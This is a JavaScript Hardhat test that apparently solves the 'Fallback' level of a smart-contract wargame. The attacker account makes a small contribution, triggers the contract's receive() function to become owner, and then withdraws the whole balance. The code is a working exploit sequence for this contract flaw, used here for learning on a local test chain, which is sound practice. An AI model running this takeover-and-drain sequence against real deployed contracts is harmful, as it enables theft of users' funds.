const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Level 1 - Fallback", function () {
  let fallback, owner, attacker;

  beforeEach(async function () {
    [owner, attacker] = await ethers.getSigners();
    const Fallback = await ethers.getContractFactory("Fallback", owner);
    fallback = await Fallback.deploy();
    await fallback.deployed();
  });

  it("should let attacker claim ownership and drain the contract", async function () {
    // first, contribute a tiny amount so contributions[attacker] > 0
    await fallback.connect(attacker).contribute({
      value: ethers.utils.parseEther("0.0001"),
    });

    // now send eth directly to trigger receive() and become owner
    await attacker.sendTransaction({
      to: fallback.address,
      value: ethers.utils.parseEther("0.0001"),
    });

    expect(await fallback.owner()).to.equal(attacker.address);

    // drain it
    await fallback.connect(attacker).withdraw();
    expect(await ethers.provider.getBalance(fallback.address)).to.equal(0);
  });
});
